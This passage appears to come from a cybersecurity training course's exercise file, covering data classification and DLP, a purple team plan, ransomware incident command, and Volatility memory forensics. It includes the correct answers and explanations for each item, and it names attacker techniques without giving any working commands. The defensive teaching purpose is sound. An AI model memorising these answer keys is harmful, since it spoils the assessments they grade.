          { id: "dana", label: "Dana Whitfield, HR Manager", cells: [{ id: "dana", column: "Role" }] },
          { id: "it", label: "The IT team that runs the file server", cells: [{ id: "it", column: "Role" }] },
          { id: "hr", label: "HR staff who open the files every day", cells: [{ id: "hr", column: "Role" }] },
        ],
        options: [
          { id: "owner", label: "Data owner: accountable for the label and who may have access" },
          { id: "custodian", label: "Data custodian: runs the systems and applies the controls the owner decides" },
          { id: "user", label: "User: follows the handling rules" },
          { id: "security", label: "The security team should own it instead" },
        ],
        answer: { dana: "owner", it: "custodian", hr: "user" },
        explanation:
          "Lesson 2: the business person owns the data and its classification, IT as custodian runs the systems and applies what the owner decides, and users follow the handling rules. Making the security team the owner of everyone's data leaves nobody who understands its value.",
      },
      {
        id: "map",
        kind: "multi",
        lesson: 3,
        prompt: "Look at the data store list. Which statements are true? Choose all that apply.",
        options: [
          { id: "dark", label: "The old export folder nobody claims is dark data: it carries risk and has no known business value, so find its owner or review it before it is deleted" },
          { id: "backups", label: "The nightly backup and the sales laptops belong in the data map, because sensitive data is copied there too" },
          { id: "owner", label: "Each store in the map should have a named data owner" },
          { id: "once", label: "One scan of the file server is enough, because data does not move" },
          { id: "skip", label: "Backups can be left out, because backups are not real data" },
        ],
        answer: ["dark", "backups", "owner"],
        explanation:
          "Lesson 3: dark data, backups, test copies and laptops are the places people forget. A data map records what exists, where, and who owns it, and discovery is regular, not one-off because data moves and grows.",
      },
      {
        id: "scan",
        kind: "single",
        lesson: 3,
        prompt: "You want to scan the HR share for card-like numbers and national identity numbers. What is the right way to do it?",
        options: [
          { id: "a", label: "Run the scan on any share you can reach, and save the matched values in a shared spreadsheet" },
          { id: "b", label: "Get the owner's approval first, scan only systems you are authorised to scan, review the hits by hand because pattern matches include false positives, and protect the results as sensitive" },
          { id: "c", label: "Accept every match as real, because a pattern match proves the data is sensitive" },
          { id: "d", label: "Skip scanning and rely on the first list of stores, because people know everything" },
        ],
        answer: "b",
        explanation:
          "Lesson 3: scan only with authority, expect false positives (a pattern such as a 16-digit number can match something harmless), and treat the report as sensitive because it points straight at the data. Interview owners first, then scan to find the surprises.",
      },
      {
        id: "states",
        kind: "table",
        lesson: 4,
        prompt: "Match each situation to the state the data is in when DLP looks at it.",
        columns: ["Situation", "State"],
        rows: [
          { id: "usb", label: "A user copies a Restricted file to a USB drive", cells: [{ id: "usb", column: "State" }] },
          { id: "mail", label: "A spreadsheet is attached to an email to an outside address", cells: [{ id: "mail", column: "State" }] },
          { id: "share", label: "Payroll files sit on the HR file share overnight", cells: [{ id: "share", column: "State" }] },
        ],
        options: [
          { id: "use", label: "Data in use (open on an endpoint)" },
          { id: "motion", label: "Data in motion (crossing a network)" },
          { id: "rest", label: "Data at rest (stored)" },
        ],
        answer: { usb: "use", mail: "motion", share: "rest" },
        explanation:
          "Lesson 4: data at rest is stored, data in motion crosses a network, and data in use is open on an endpoint (copy, print, save to USB). Endpoint, network and cloud DLP cover different states, so watching only email leaves the USB and cloud-upload routes open.",
      },
      {
        id: "rollout",
        kind: "order",
        lesson: 4,
        prompt: "The sample alert came from a policy in monitor mode. Put the DLP rollout in order.",
        items: [
          { id: "block", label: "Move the tuned policy to block, telling users how to ask for an approved exception" },
          { id: "pick", label: "Pick two or three high-value cases, such as personal data in outbound email" },
          { id: "warn", label: "Warn the user and ask for a business justification" },
          { id: "monitor", label: "Run the policy in monitor mode and log the matches" },
          { id: "tune", label: "Review the results with the data owners and tune the rules, adding approved partners as time-limited exceptions" },
        ],
        answer: ["pick", "monitor", "tune", "warn", "block"],
        explanation:
          "Lesson 4: start small, monitor, tune with the owners, then warn and finally block once false positives are under control. Starting in block mode stops legitimate work and teaches staff to find ways around it. The alert itself is a security event for the SIEM and for someone to triage, with HR involved because it concerns a member of staff.",
      },
      {
        id: "rules",
        kind: "multi",
        lesson: 5,
        prompt: "Which handling rules suit Restricted data? Choose all that apply.",
        options: [
          { id: "enc", label: "Encrypted at rest and in transit" },
          { id: "named", label: "Shared only with named people, and each access logged" },
          { id: "personal", label: "Never sent to a personal email address" },
          { id: "dispose", label: "Destroyed with a method that matches the label, with a destruction record for the media" },
          { id: "forever", label: "Kept for ever, just in case, including in every backup" },
        ],
        answer: ["enc", "named", "personal", "dispose"],
        explanation:
          "Lesson 5: handling rules cover storage, sharing, sending, logging and disposal for each label. Keeping everything for ever enlarges the damage of any breach, and backups must follow the same retention rules as the originals or deleted data lives on in them.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "purple-teaming-and-adversary-emulation",
    slug: "run-a-purple-team-exercise-on-a-threat-group",
    ticket: {
      id: "REQ-4041",
      title: "Run a Purple Team Exercise on a Threat Group",
      priority: "Normal",
      from: "Dana Whitfield, Head of Security",
      request:
        "Intelligence says a group we call HARBOUR HERON targets regional retailers like us. Plan a purple team exercise in the lab, record what we detect, and hand the gaps to detection engineering.",
      requirements: [
        "Use the evidence on this page: Dana's note, the lab inventory and the first results table.",
        "Complete all eight parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Dana's note",
        kind: "email",
        body:
          "Subject: Purple team on HARBOUR HERON\n\nHi,\nThe threat intelligence brief says HARBOUR HERON goes after regional retailers: it phishes a user, lists domain accounts, reaches for credentials on the workstation, then moves to a file server over SMB and sets a scheduled task to stay in. I want to know which of those steps we would notice. We have a lab domain, lab.example, that copies our logging. I would like a plan I can sign, and a clear list of what we need to fix afterwards.\nDana",
      },
      {
        id: "lab",
        title: "Lab inventory",
        kind: "table",
        body:
          "Host | Address | Notes\nWS-LAB01 | 192.0.2.21 | Windows workstation, Sysmon installed, snapshot taken\nFS-LAB01 | 192.0.2.31 | File server, Sysmon installed, snapshot taken\nDC-LAB01 | 192.0.2.11 | Domain controller for lab.example\nProduction network | 198.51.100.0/24 | No route from the lab; not part of this exercise",
      },
      {
        id: "results",
        title: "Results from the first run (notes by the facilitator)",
        kind: "table",
        body:
          "Step | Technique | What the defenders saw\n1 | T1087.002 Account Discovery: Domain | The command line is in Security event 4688 and Sysmon 1. No alert fired.\n2 | T1003.001 OS Credential Dumping: LSASS | The EDR raised an alert named LSASS access 40 seconds later, with user, host and process.\n3 | T1021.002 Remote Services: SMB/Windows Admin Shares | Event 5140 is on FS-LAB01 only. No alert fired.\n4 | T1053.005 Scheduled Task | Event 4698 is not enabled on workstations. Nothing was recorded.",
      },
    ],
    parts: [
      {
        id: "first",
        kind: "single",
        lesson: 1,
        prompt: "Dana wants to start the exercise tomorrow. What must exist before any technique is run?",
        options: [
          { id: "a", label: "Written authorisation and an agreed scope: the systems, techniques, dates, people to tell and what is off limits" },
          { id: "b", label: "A list of every ATT&CK technique so nothing is left out" },
          { id: "c", label: "A promise from the emulator not to tell the SOC anything" },
          { id: "d", label: "A real ransomware sample so the test is realistic" },
        ],
        answer: "a",
        explanation:
          "Lesson 1: an exercise is a planned, authorised test, and the scope and permission come first and in writing. A narrow goal beats testing everything, and nothing real or harmful is needed.",
      },
      {
        id: "scope",
        kind: "multi",
        lesson: 1,
        prompt: "Which items belong in the one-page plan Dana will sign?",
        options: [
          { id: "goal", label: "The question the exercise answers, for example whether the four HARBOUR HERON steps would be noticed" },
          { id: "hosts", label: "The lab hosts in scope and an out-of-scope list that names the production network" },
          { id: "window", label: "The time window and a stop word the emulator must obey" },
          { id: "roles", label: "The people and roles: emulator, defenders, facilitator and the approving sponsor" },
          { id: "prod", label: "A note that the file server in production may also be tested \"for realism\"" },
          { id: "secret", label: "A rule that nobody, not even management, may be told in advance" },
        ],
        answer: ["goal", "hosts", "window", "roles"],
        explanation:
          "Lesson 1: a plan names the goal, scope, out-of-scope systems, window, stop signal and people. Testing production without safeguards and hiding the exercise from everyone are the mistakes the lesson warns about. Keeping some staff unaware is allowed only when it is the agreed design and management has approved it.",
      },
      {
        id: "plan",
        kind: "single",
        lesson: 2,
        prompt: "How should the emulation plan be built from the intelligence brief?",
        options: [
          { id: "a", label: "Take the behaviours in the brief, map each to an ATT&CK technique ID and put them in attack-chain order with the expected telemetry for each step" },
          { id: "b", label: "List the tool names from the brief and run every one of them" },
          { id: "c", label: "Pick the techniques that are easiest to run, whichever group uses them" },
          { id: "d", label: "Copy a plan for a group that attacks banks, because it is longer" },
        ],
        answer: "a",
        explanation:
          "Lesson 2: emulate a realistic actor by turning behaviours (not just tools) into ATT&CK techniques, ordering them as a chain, and writing the expected telemetry down as the answer key. A plan for a group with no reason to target you tests the wrong thing.",
      },
      {
        id: "ransom",
        kind: "single",
        lesson: 2,
        prompt: "The brief says HARBOUR HERON ends with ransomware. How should the exercise cover that last step?",
        options: [
          { id: "a", label: "Test the earlier steps, and for the final step use a harmless script that only touches test files in the lab" },
          { id: "b", label: "Run a real encryptor on the lab file server and hope the snapshot works" },
          { id: "c", label: "Run a real encryptor against a production share outside the window" },
          { id: "d", label: "Skip the plan entirely and only talk about it" },
        ],
        answer: "a",
        explanation:
          "Lesson 2: substitute safe actions for harmful ones. You do not need a real encryptor to test ransomware detection, and real malware is a mistake the lesson names.",
      },
      {
        id: "run",
        kind: "order",
        lesson: 3,
        prompt: "Put the way to run one atomic test in the lab in order.",
        items: [
          { id: "cleanup", label: "Run the cleanup and revert the VM to its snapshot" },
          { id: "run", label: "Run one test, then tell the defenders so they can search for it" },
          { id: "snap", label: "Take a snapshot of the lab VM" },
          { id: "time", label: "Note the exact start time" },
          { id: "read", label: "Read what the test does and check its prerequisites" },
        ],
        answer: ["snap", "read", "time", "run", "cleanup"],
        explanation:
          "Lesson 3: snapshot first, read the test before running it, note the time so evidence can be matched, run one test at a time, then clean up and revert so no accounts or scheduled tasks are left behind. Only ever do this in a lab you own.",
      },
      {
        id: "classify",
        kind: "table",
        lesson: 4,
        prompt: "Classify each step from the facilitator's notes as detected, logged or missed.",
        columns: ["Step", "Result"],
        rows: [
          { id: "s1", label: "Step 1, T1087.002: command line in 4688 and Sysmon 1, no alert", cells: [{ id: "s1", column: "Result" }] },
          { id: "s2", label: "Step 2, T1003.001: EDR alert after 40 seconds with user, host and process", cells: [{ id: "s2", column: "Result" }] },
          { id: "s3", label: "Step 3, T1021.002: event 5140 on FS-LAB01 only, no alert", cells: [{ id: "s3", column: "Result" }] },
          { id: "s4", label: "Step 4, T1053.005: event 4698 not enabled, nothing recorded", cells: [{ id: "s4", column: "Result" }] },
        ],
        options: [
          { id: "detected", label: "Detected" },
          { id: "logged", label: "Logged" },
          { id: "missed", label: "Missed" },
          { id: "blocked", label: "Blocked, with no log or alert" },
          { id: "partial", label: "Partial: only some variants seen" },
        ],
        answer: { s1: "logged", s2: "detected", s3: "logged", s4: "missed" },
        explanation:
          "Lesson 4: detected means an alert fired and was seen, logged means the evidence exists but no alert fired, and missed means nothing useful was recorded. Steps 1 and 3 have data, so detections can be written; step 4 has no data, so logging comes first.",
      },
      {
        id: "backlog",
        kind: "table",
        lesson: 5,
        prompt: "Choose the first ticket to raise for each result.",
        columns: ["Result", "First ticket"],
        rows: [
          { id: "b1", label: "Step 1: logged on the lab hosts, no alert", cells: [{ id: "b1", column: "First ticket" }] },
          { id: "b3", label: "Step 3: logged on FS-LAB01 only", cells: [{ id: "b3", column: "First ticket" }] },
          { id: "b4", label: "Step 4: missed because 4698 is not enabled on workstations", cells: [{ id: "b4", column: "First ticket" }] },
        ],
        options: [
          { id: "detection", label: "A detection ticket for the backlog" },
          { id: "logging", label: "A logging request to enable the audit policy" },
          { id: "logdetect", label: "A logging request for the other servers, then a detection ticket" },
          { id: "close", label: "Close it: the test worked" },
        ],
        answer: { b1: "detection", b3: "logdetect", b4: "logging" },
        explanation:
          "Lesson 5: logged results become detection tasks, and missed results become logging tasks first, with detection after the data arrives. Step 3 needs both: the data is only on one server, so collect it everywhere before relying on a rule.",
      },
      {
        id: "close",
        kind: "single",
        lesson: 5,
        prompt: "Endpoint engineering says the audit policy for step 4 is now enabled. When can the ticket be closed?",
        options: [
          { id: "a", label: "After rerunning the same atomic test in the lab and confirming the result changed to detected" },
          { id: "b", label: "Straight away, because the policy change was approved" },
          { id: "c", label: "After a month with no complaints" },
          { id: "d", label: "When the report is sent to Dana, whether or not the test is rerun" },
        ],
        answer: "a",
        explanation:
          "Lesson 5: close the loop by retesting. Only when the same test shows the result has changed is the ticket done. Every ticket also needs an owner and a date.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "incident-command-and-crisis-management",
    slug: "lead-the-incident-bridge",
    ticket: {
      id: "INC-4074",
      title: "Lead the Incident Bridge",
      priority: "Critical",
      from: "Sam Okoye, Chief Information Security Officer",
      request:
        "Ransomware is spreading on our file servers and the bridge is already chaotic. You are the incident commander. Set up the roles and the rhythm, protect the evidence and the legal position, get the notification clocks right and tell us what to say to customers.",
      requirements: [
        "Use the evidence on this page: Sam's note, the bridge notes, the timeline of what has arrived and the company profile.",
        "Complete all ten parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Sam's note",
        kind: "email",
        body:
          "Subject: Please take command\n\nHi,\nI am on the bridge but I have never run an incident this size and half the company has joined. Aisha Rahman (security manager, trained as an incident commander) is here too. I would rather you led. The facts are in the notes below. Everything is real and this is our own network, so you have full authority to direct the response. Please get us organised.\nSam",
      },
      {
        id: "bridge",
        title: "Bridge notes at 02:25 UTC",
        kind: "note",
        body:
          "- 02:00Z: EDR alert; file server FS01 is encrypting files.\n- Eleven people are on the bridge, including several managers who have no role in the response.\n- Everyone is talking on the company chat and email, which use the same directory as the compromised domain admin account.\n- Nobody is writing anything down; actions are being agreed by voice.\n- The IC has been reading firewall logs for twenty minutes.\n- There is no plan for when the next update will happen.",
      },
      {
        id: "timeline",
        title: "What has arrived since (UTC)",
        kind: "log",
        body:
          "03:10Z  Analyst confirms customer names and addresses (EU residents) are on the encrypted share.\n03:25Z  Analyst: \"The attacker probably got in through the VPN\" (no evidence yet).\n03:40Z  Insurance broker's out-of-hours line identified; policy requires prompt notice and approved vendors.\n04:05Z  Customer Northgate Retail rings asking whether their data is affected.\n04:30Z  Draft customer message needed.",
      },
      {
        id: "profile",
        title: "Company and obligations",
        kind: "table",
        body:
          "Item | Detail\nCompany | Harbourview Logistics, privately owned, 400 staff, EU and UK customers\nPersonal data | Customer names and addresses held on the file share\nNIS2 | Covered entity (transport sector)\nNorthgate Retail contract | Supplier must tell Northgate within 48 hours of becoming aware of an incident affecting their data\nUS listing | None; not an SEC registrant\nPolicy | Cyber insurance with notice conditions and approved vendor panel\nCounsel | An outside law firm is on retainer",
      },
    ],
    parts: [
      {
        id: "ic",
        kind: "single",
        lesson: 1,
        prompt: "Sam (CISO, no incident command training) and Aisha Rahman (security manager, trained incident commander) are both on the bridge. Who should run it, and how?",
        options: [
          { id: "a", label: "Aisha is incident commander after a clear handover (\"You are now IC\"), and Sam backs her up and handles executive briefings." },
          { id: "b", label: "Sam, because he is the most senior person present." },
          { id: "c", label: "Whoever speaks the loudest, so that decisions are fast." },
          { id: "d", label: "No single person: the managers on the bridge vote on each action." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: the IC is the person with the skill to run the incident, not the most senior person present, and takes over by an explicit handover. Roles belong to functions, not titles, and one named person decides.",
      },
      {
        id: "roles",
        kind: "table",
        lesson: 1,
        prompt: "Assign each duty to the right role.",
        columns: ["Duty", "Role"],
        rows: [
          { id: "analysts", label: "Directs the analysts and responders", cells: [{ id: "analysts", column: "Role" }] },
          { id: "log", label: "Keeps the timestamped record of events and decisions", cells: [{ id: "log", column: "Role" }] },
          { id: "messages", label: "Writes and sends the messages to staff and customers", cells: [{ id: "messages", column: "Role" }] },
          { id: "breach", label: "Advises on whether this is a reportable breach", cells: [{ id: "breach", column: "Role" }] },
          { id: "insurer", label: "Is the contact for the insurer and regulators", cells: [{ id: "insurer", column: "Role" }] },
        ],
        options: [
          { id: "tech", label: "Technical lead" },
          { id: "scribe", label: "Scribe" },
          { id: "comms", label: "Communications lead" },
          { id: "legal", label: "Legal and privacy lead" },
          { id: "liaison", label: "Liaison" },
          { id: "ic", label: "Incident commander" },
          { id: "business", label: "Business or operations lead" },
        ],
        answer: { analysts: "tech", log: "scribe", messages: "comms", breach: "legal", insurer: "liaison" },
        explanation:
          "Lesson 1: the technical lead directs analysts, the scribe records, the communications lead owns messages, the legal and privacy lead decides what is reportable, and the liaison deals with regulators, the insurer and other outside parties. The IC coordinates and does not do the hands-on work.",
      },
      {
        id: "bridge",
        kind: "multi",
        lesson: 2,
        prompt: "Which changes should the IC make to the bridge described in the notes? Choose all that apply.",
        options: [
          { id: "scribe", label: "Name a scribe to keep a timestamped log and a decision log" },
          { id: "oob", label: "Move the response to an out-of-band channel, such as a phone bridge or a separate tenant, because the attacker may read company email and chat" },
          { id: "roles", label: "Limit the bridge to people with a role and give everyone else a read-only summary" },
          { id: "delegate", label: "Hand the log reading to the technical lead and stay on coordination" },
          { id: "cadence", label: "Set a check-in cadence, such as every 30 minutes, and say when the next one is" },
          { id: "chat", label: "Keep using company chat, since it is faster" },
          { id: "open", label: "Keep all eleven people on the live bridge so that nobody feels left out" },
        ],
        answer: ["scribe", "oob", "roles", "delegate", "cadence"],
        explanation:
          "Lesson 2: keep a scribe and a decision log, use out-of-band communication when normal tools may be compromised, keep spectators off the bridge, and set a cadence. Lesson 1: the IC coordinates and does not read logs.",
      },
      {
        id: "checkin",
        kind: "order",
        lesson: 2,
        prompt: "Put the parts of a check-in in order.",
        items: [
          { id: "decisions", label: "Decisions needed from the IC" },
          { id: "new", label: "What is new since the last check-in" },
          { id: "readback", label: "Read back the actions and owners" },
          { id: "blocked", label: "What is blocked" },
          { id: "next", label: "What each lead is doing next" },
        ],
        answer: ["new", "next", "blocked", "decisions", "readback"],
        explanation:
          "Lesson 2: a check-in covers what is new, what each lead does next, what is blocked and the decisions needed, and ends by reading back the actions and owners. The IC keeps it to minutes.",
      },
      {
        id: "facts",
        kind: "table",
        lesson: 2,
        prompt: "How should the scribe record each statement from the timeline?",
        columns: ["Statement", "Type"],
        rows: [
          { id: "pii", label: "Customer names and addresses are on the encrypted share (confirmed 03:10Z)", cells: [{ id: "pii", column: "Type" }] },
          { id: "vpn", label: "The attacker probably got in through the VPN", cells: [{ id: "vpn", column: "Type" }] },
          { id: "email", label: "The attacker can read company email, so treat it as unsafe", cells: [{ id: "email", column: "Type" }] },
        ],
        options: [
          { id: "fact", label: "Fact" },
          { id: "hypothesis", label: "Hypothesis" },
          { id: "assumption", label: "Assumption" },
          { id: "decision", label: "Decision" },
          { id: "action", label: "Action" },
        ],
        answer: { pii: "fact", vpn: "hypothesis", email: "assumption" },
        explanation:
          "Lesson 2: separate facts, assumptions and hypotheses. The confirmed data location is a fact, the VPN entry is a hypothesis until evidence shows it, and treating email as unsafe is a working assumption you plan around.",
      },
      {
        id: "legal",
        kind: "multi",
        lesson: 3,
        prompt: "What should the IC do about the legal and insurance side? Choose all that apply.",
        options: [
          { id: "counsel", label: "Involve outside counsel now, and ask counsel whether it should engage the forensic firm and direct its work" },
          { id: "insurer", label: "Notify the insurer promptly through its incident line and use approved vendors" },
          { id: "hold", label: "Issue a legal hold so that logs, tickets and messages about the incident are kept" },
          { id: "speculate", label: "Keep written messages to facts and avoid guessing at blame or calling it a \"breach\" before counsel decides" },
          { id: "report", label: "Email the full forensic report to all managers as soon as it exists" },
          { id: "clean", label: "Delete the ransom note and temporary files to tidy up" },
          { id: "pay", label: "Decide on a ransom payment on the bridge, since it is a technical matter" },
        ],
        answer: ["counsel", "insurer", "hold", "speculate"],
        explanation:
          "Lesson 3: involve legal and counsel early, meet the insurer's notice conditions, preserve records with a legal hold and avoid written speculation. Spreading the forensic report weakens any protection, deleting evidence is wrong, and a ransom payment is a business and legal decision.",
      },
      {
        id: "matrix",
        kind: "table",
        lesson: 4,
        prompt: "Complete the notification matrix for Harbourview. Pick the deadline for each notice, counted from when the company becomes aware.",
        columns: ["Notice", "Deadline"],
        rows: [
          { id: "gdpr", label: "Supervisory authority, for the personal data breach (GDPR)", cells: [{ id: "gdpr", column: "Deadline" }] },
          { id: "nis2", label: "Early warning of a significant incident (NIS2)", cells: [{ id: "nis2", column: "Deadline" }] },
          { id: "northgate", label: "Northgate Retail, under its contract", cells: [{ id: "northgate", column: "Deadline" }] },
        ],
        options: [
          { id: "h24", label: "24 hours" },
          { id: "h48", label: "48 hours" },
          { id: "h72", label: "72 hours" },
          { id: "d4", label: "Four business days" },
          { id: "d60", label: "60 days" },
        ],
        answer: { gdpr: "h72", nis2: "h24", northgate: "h48" },
        explanation:
          "Lesson 4: GDPR is within 72 hours of becoming aware where feasible, a NIS2 early warning is within 24 hours, and the contract in the profile says 48 hours. The four business days and 60 days belong to SEC and HIPAA rules, which do not apply. Confirm every date with counsel, since rules change.",
      },
      {
        id: "clock",
        kind: "single",
        lesson: 4,
        prompt: "The scribe logged 03:10Z, \"confirmed customer personal data in the encrypted share\". What is the IC's job about the notification clocks?",
        options: [
          { id: "a", label: "Give counsel the facts quickly, make sure the time of each key discovery is logged, and let counsel decide when each clock started." },
          { id: "b", label: "Wait until the investigation finishes so the notice is complete, then decide." },
          { id: "c", label: "Decide alone that the clock starts when the final report is signed." },
          { id: "d", label: "Skip regulator notices and send only the customer message." },
        ],
        answer: "a",
        explanation:
          "Lesson 4: when the clock starts is a legal decision for counsel, and the IC gives them facts fast and records the time of each key discovery. An initial notice with what is known, updated later, is normal, and waiting for the full investigation is a listed mistake.",
      },
      {
        id: "holding",
        kind: "single",
        lesson: 5,
        prompt: "Northgate has asked about their data. Which draft is the best holding message to send at 04:30Z?",
        options: [
          { id: "a", label: "\"We detected a security incident on some of our systems and have contained part of it. We are investigating with external experts and do not yet know whether your data was affected. We will update you by 10:00 UTC. Contact: incident@example.com.\"" },
          { id: "b", label: "\"We can confirm that no customer data was taken.\"" },
          { id: "c", label: "\"A supplier's careless update caused this. We will say more when the investigation is over.\"" },
          { id: "d", label: "No message until the investigation is complete." },
        ],
        answer: "a",
        explanation:
          "Lesson 5: a good update says what we know, what we do not know, what we are doing and when you will hear next. Do not promise \"no data was taken\" without evidence, do not blame others before the facts are clear, and do not go silent.",
      },
      {
        id: "exec",
        kind: "multi",
        lesson: 5,
        prompt: "What goes in the executive briefing? Choose all that apply.",
        options: [
          { id: "status", label: "Current status" },
          { id: "impact", label: "Business impact" },
          { id: "decisions", label: "Decisions needed from the executives" },
          { id: "next", label: "The time of the next update" },
          { id: "logs", label: "The full firewall log excerpt, so they can see for themselves" },
          { id: "attacker", label: "Our best guess at which criminal group is responsible" },
        ],
        answer: ["status", "impact", "decisions", "next"],
        explanation:
          "Lesson 5: executive briefings are short: status, business impact, decisions needed and the next update time. Raw logs are for analysts, and naming an attacker without evidence is speculation.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "memory-forensics",
    slug: "find-the-injected-process-in-a-memory-image",
    ticket: {
      id: "INC-4071",
      title: "Find the Injected Process in a Memory Image",
      priority: "High",
      from: "Marcus Reyes, SOC Lead",
      request:
        "A finance workstation is making an odd outbound connection. Memory has been captured from our own host (you are authorised to examine it). Using the Volatility 3 output, find the hollowed process, extract its command and control address and tell us what to search for on other hosts.",
      requirements: [
        "Use the evidence on this page: Marcus's note, the process tree, the command lines, the network scan and the malfind results.",
        "Complete all nine parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Marcus's note",
        kind: "email",
        body:
          "Subject: FIN-WS-07 and a strange connection\n\nHi,\nThe firewall flagged FIN-WS-07 (10.20.4.31) talking to an address we do not know. The user, J. Tran, opened an invoice in Word about twenty minutes ago and says the machine felt slow after. The host is still on, but it is a finance machine and my colleague wants to reboot it to be safe. I would rather keep the evidence. Please tell me what to do first and then work through the output below.\nMarcus",
      },
      {
        id: "pstree",
        title: "vol -f fin-ws-07.raw windows.pstree (abridged)",
        kind: "log",
        body:
          "PID   PPID  ImageFileName   Path\n4     0     System          -\n660   540   services.exe    C:\\Windows\\System32\\services.exe\n808   660   svchost.exe     C:\\Windows\\System32\\svchost.exe\n912   660   svchost.exe     C:\\Windows\\System32\\svchost.exe\n3412  3380  explorer.exe    C:\\Windows\\explorer.exe\n3720  3412  WINWORD.EXE     C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE\n3128  3720  svchost.exe     C:\\Users\\jtran\\AppData\\Local\\Temp\\svchost.exe\n5120  3412  msedge.exe      C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe",
      },
      {
        id: "cmdline",
        title: "vol -f fin-ws-07.raw windows.cmdline (abridged)",
        kind: "log",
        body:
          "PID   Process        Args\n808   svchost.exe    C:\\Windows\\system32\\svchost.exe -k DcomLaunch -p\n912   svchost.exe    C:\\Windows\\system32\\svchost.exe -k netsvcs -p\n3720  WINWORD.EXE    \"C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE\" /n \"C:\\Users\\jtran\\Downloads\\invoice-2291.docm\"\n3128  svchost.exe    C:\\Users\\jtran\\AppData\\Local\\Temp\\svchost.exe\n5120  msedge.exe     \"C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe\"",
      },
      {
        id: "netscan",
        title: "vol -f fin-ws-07.raw windows.netscan (abridged)",
        kind: "log",
        body:
          "Proto  LocalAddr          ForeignAddr         State        PID   Owner\nTCPv4  0.0.0.0:135        0.0.0.0:0           LISTENING    808   svchost.exe\nTCPv4  0.0.0.0:445        0.0.0.0:0           LISTENING    4     System\nTCPv4  10.20.4.31:50201   198.51.100.20:443   ESTABLISHED  5120  msedge.exe\nTCPv4  10.20.4.31:50412   203.0.113.77:443    ESTABLISHED  3128  svchost.exe",
      },
      {
        id: "malfind",
        title: "vol -f fin-ws-07.raw windows.malfind (abridged)",
        kind: "log",
        body:
          "PID   Process       Start VPN   Protection              Private  First bytes\n3128  svchost.exe   0x1f0000    PAGE_EXECUTE_READWRITE  Yes      4d 5a 90 00 03 00 00 00 (MZ header)\n5120  msedge.exe    0x2a30000   PAGE_EXECUTE_READWRITE  Yes      48 8b c4 48 89 58 08 48 (machine code, no MZ header)",
      },
    ],
    parts: [
      {
        id: "first",
        kind: "single",
        lesson: 1,
        prompt: "Marcus's colleague wants to reboot FIN-WS-07. What should happen first?",
        options: [
          { id: "a", label: "Isolate the host from the network but leave it powered on, then capture memory." },
          { id: "b", label: "Reboot it, which clears anything malicious, then examine the disk." },
          { id: "c", label: "Power it off now so the attacker cannot continue." },
          { id: "d", label: "Delete the invoice and run an antivirus scan before doing anything else." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: a shutdown clears memory, which holds the running processes, connections and any code that never reached the disk. Isolating the host keeps it running and keeps the evidence, and memory is the most fragile evidence, so it is collected first.",
      },
      {
        id: "steps",
        kind: "order",
        lesson: 2,
        prompt: "Put the acquisition steps in the order to do them.",
        items: [
          { id: "hash", label: "Calculate a SHA-256 hash of the image" },
          { id: "readonly", label: "Store the original image read-only and analyse a copy" },
          { id: "isolate", label: "Isolate the host from the network and leave it running" },
          { id: "record", label: "Record host, UTC time, tool and version, who ran it and the hash" },
          { id: "capture", label: "Run the tool from external trusted media, writing the image to a different drive" },
        ],
        answer: ["isolate", "capture", "hash", "record", "readonly"],
        explanation:
          "Lessons 1 and 2: isolate without powering off, capture from trusted media to another drive, hash the image straight after, write the details and hash in the case notes, then keep the original read-only and work on copies.",
      },
      {
        id: "mistakes",
        kind: "multi",
        lesson: 2,
        prompt: "Which actions would damage or weaken the evidence? Choose all that apply.",
        options: [
          { id: "save", label: "Saving the memory image to the workstation's own disk" },
          { id: "reboot", label: "Rebooting first to get a clean machine" },
          { id: "install", label: "Installing the analysis tools on the suspect workstation" },
          { id: "media", label: "Running the capture tool from external media" },
          { id: "hashed", label: "Hashing the image after capture" },
        ],
        answer: ["save", "reboot", "install"],
        explanation:
          "Lesson 2: do not install anything on the suspect machine or save the image to its own disk, and a reboot loses memory. Running from external media and hashing the image are the right habits.",
      },
      {
        id: "info",
        kind: "single",
        lesson: 3,
        prompt: "The image is on the analyst's workstation. Which Volatility 3 plugin should run first?",
        options: [
          { id: "a", label: "windows.info, to confirm what operating system and symbols Volatility sees" },
          { id: "b", label: "windows.malfind, because injection is the likely cause" },
          { id: "c", label: "Every plugin at once, then read whatever looks odd" },
          { id: "d", label: "windows.pslist alone, since it is the complete process list" },
        ],
        answer: "a",
        explanation:
          "Lesson 3: the first step is always windows.info, because everything after it depends on the right operating system and symbol tables. Running everything and reading none of it, or trusting pslist alone, are listed mistakes.",
      },
      {
        id: "plugins",
        kind: "table",
        lesson: 3,
        prompt: "Pick the plugin that answers each question.",
        columns: ["Question", "Plugin"],
        rows: [
          { id: "parent", label: "Which process started which?", cells: [{ id: "parent", column: "Plugin" }] },
          { id: "args", label: "What arguments was a process started with?", cells: [{ id: "args", column: "Plugin" }] },
          { id: "conn", label: "Which process owns this outbound connection?", cells: [{ id: "conn", column: "Plugin" }] },
          { id: "rwx", label: "Is there executable memory with no file behind it?", cells: [{ id: "rwx", column: "Plugin" }] },
          { id: "hidden", label: "Is a process hidden from the normal list or already exited?", cells: [{ id: "hidden", column: "Plugin" }] },
        ],
        options: [
          { id: "pstree", label: "windows.pstree" },
          { id: "cmdline", label: "windows.cmdline" },
          { id: "netscan", label: "windows.netscan" },
          { id: "malfind", label: "windows.malfind" },
          { id: "psscan", label: "windows.psscan" },
          { id: "pslist", label: "windows.pslist" },
          { id: "handles", label: "windows.handles" },
          { id: "info", label: "windows.info" },
        ],
        answer: { parent: "pstree", args: "cmdline", conn: "netscan", rwx: "malfind", hidden: "psscan" },
        explanation:
